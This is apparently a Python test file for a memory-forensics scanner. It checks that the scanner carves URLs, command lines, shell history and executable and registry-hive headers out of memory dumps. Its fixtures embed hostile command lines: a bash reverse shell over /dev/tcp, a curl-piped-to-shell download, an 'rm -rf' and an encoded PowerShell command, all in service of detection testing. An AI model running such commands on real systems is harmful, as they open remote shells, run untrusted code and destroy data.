"""Symbol-less memory artifacts (T-059c): strings, command lines, shell history, executable/hive headers."""
import struct

from analizator.memory.dump import open_dump
from analizator.memory.scan import Options, scan_dump
from tests import memory_build as mb

PAGE = mb.PAGE


def _scan(data: bytes) -> list:
    d = open_dump(lambda o, n: data[o:o + n], len(data))
    return list(scan_dump(d, Options([], None, False, 100, carve=True), []))


def _pe_page() -> bytes:
    p = bytearray(PAGE)
    p[0:2] = b"MZ"
    struct.pack_into("<I", p, 0x3C, 0x80)
    p[0x80:0x84] = b"PE\0\0"
    struct.pack_into("<HHIIIHH", p, 0x84, 0x8664, 2, 0x5F3E2A10, 0, 0, 0xF0, 0x2022)
    struct.pack_into("<H", p, 0x98, 0x20B)
    struct.pack_into("<I", p, 0x98 + 56, 0x26000)
    struct.pack_into("<H", p, 0x98 + 68, 2)
    p[0x98 + 0xF0:0x98 + 0xF0 + 5] = b".text"
    p[0x98 + 0xF0 + 40:0x98 + 0xF0 + 45] = b".data"
    return bytes(p)


def _macho_page() -> bytes:
    p = bytearray(PAGE)
    name = b"/usr/lib/libevil.dylib\0"
    lc_id = struct.pack("<IIIIII", 0xD, 24 + len(name), 24, 0, 0, 0) + name
    lc_uuid = struct.pack("<II", 0x1B, 24) + bytes(range(16))
    struct.pack_into("<IIIIIII", p, 0, 0xFEEDFACF, 0x0100000C, 0, 6, 2, len(lc_id) + 24, 0)
    p[32:32 + len(lc_uuid) + len(lc_id)] = lc_uuid + lc_id
    return bytes(p)


def _elf_page() -> bytes:
    note = struct.pack("<III", 4, 20, 3) + b"GNU\0" + bytes(range(20))
    p = bytearray(PAGE)
    p[0:16] = b"\x7fELF\x02\x01\x01" + b"\0" * 9
    struct.pack_into("<HHIQQQIHHHHHH", p, 16, 3, 62, 1, 0, 64, 0, 0, 64, 56, 1, 0, 0, 0)
    struct.pack_into("<IIQQQQQQ", p, 64, 4, 4, 0x200, 0, 0, len(note), len(note), 4)
    p[0x200:0x200 + len(note)] = note
    return bytes(p)


def _regf_page() -> bytes:
    p = bytearray(PAGE)
    p[0:4] = b"regf"
    struct.pack_into("<IIQ", p, 4, 7, 6, 133_000_000_000_000_000)
    name = "\\REGISTRY\\MACHINE\\SAM".encode("utf-16-le")
    p[0x30:0x30 + len(name)] = name
    return bytes(p)


def test_strings_counted_and_utf16():
    text = bytearray(PAGE * 2)
    a = b"GET http://evil.example.com/a.bin\" x admin@corp.example.org 10.1.2.3:4444 1.2.3:5 "
    text[100:100 + len(a)] = a
    u = "see https://c2.example.net/beacon?id=7 now".encode("utf-16-le")
    text[2000:2000 + len(u)] = u
    text[5000:5000 + 33] = b"http://evil.example.com/a.bin, ok"
    arts = {(x.kind, x.data["value"]): x.data for x in _scan(bytes(text)) if "value" in x.data}
    assert arts[("memory_url", "http://evil.example.com/a.bin")]["count"] == 2
    assert arts[("memory_url", "https://c2.example.net/beacon?id=7")]["phys"] == 2000 + 8
    assert ("memory_email", "admin@corp.example.org") in arts and ("memory_endpoint", "10.1.2.3:4444") in arts
    assert not any(k[1].startswith("1.2.3") for k in arts)


def test_suspicious_command_lines_and_history():
    buf = bytearray(PAGE * 2)
    ps = "powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA".encode("utf-16-le")
    buf[10:10 + len(ps)] = ps
    sh = b"bash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n"
    buf[3000:3000 + len(sh)] = sh
    hist = b"#1734260000\ncurl http://x.example/i.sh | sh\n#1734260060\nrm -rf /tmp/x\n"
    buf[5000:5000 + len(hist)] = hist
    arts = _scan(bytes(buf))
    cmds = {a.data["rule"]: a for a in arts if a.kind == "memory_cmdline"}
    assert cmds["powershell encoded command"].data["encoding"] == "utf-16-le"
    assert cmds["powershell encoded command"].attack == ("T1059.001",)
    assert cmds["reverse shell"].data["phys"] == 3000 and "download piped to shell" in cmds
    hist_arts = [a for a in arts if a.kind == "memory_shell_history"]
    assert [(a.timestamp_ns, a.data["command"]) for a in hist_arts] == [
        (1734260000 * 10**9, "curl http://x.example/i.sh | sh"), (1734260060 * 10**9, "rm -rf /tmp/x")]


def test_headers_at_page_starts_only():
    pe = _pe_page()
    misaligned = bytearray(PAGE)
    misaligned[512:512 + 0x200] = pe[:0x200]
    data = pe + _macho_page() + _elf_page() + _regf_page() + bytes(misaligned)
    arts = [a for a in _scan(mb.lime([(0x10000, data)])) if a.kind in ("memory_image", "memory_hive")]
    by = {a.data["type"]: a for a in arts}
    assert len(arts) == 4
    assert by["pe"].data["key"] == "5F3E2A1026000" and by["pe"].data["dll"] and by["pe"].data["sections"] == [".text", ".data"]
    assert by["macho"].data["uuid"] == bytes(range(16)).hex().upper()
    assert by["macho"].data["dylib_name"] == "/usr/lib/libevil.dylib" and by["macho"].data["file_type"] == "dylib"
    assert by["elf"].data["build_id"] == bytes(range(20)).hex() and by["elf"].data["elf_type"] == "dyn"
    hive = by["registry_hive"]
    assert hive.data["name"] == "\\REGISTRY\\MACHINE\\SAM" and hive.data["dirty"] and hive.timestamp_ns is not None
    assert by["pe"].data["phys"] == 0x10000


def test_carving_survives_garbage():
    import random

    rnd = random.Random(59)
    for magic in (b"MZ", b"\x7fELF", b"\xcf\xfa\xed\xfe", b"regf"):
        for _ in range(30):
            page = bytearray(rnd.randbytes(PAGE))
            page[:len(magic)] = magic
            _scan(bytes(PAGE) + bytes(page))
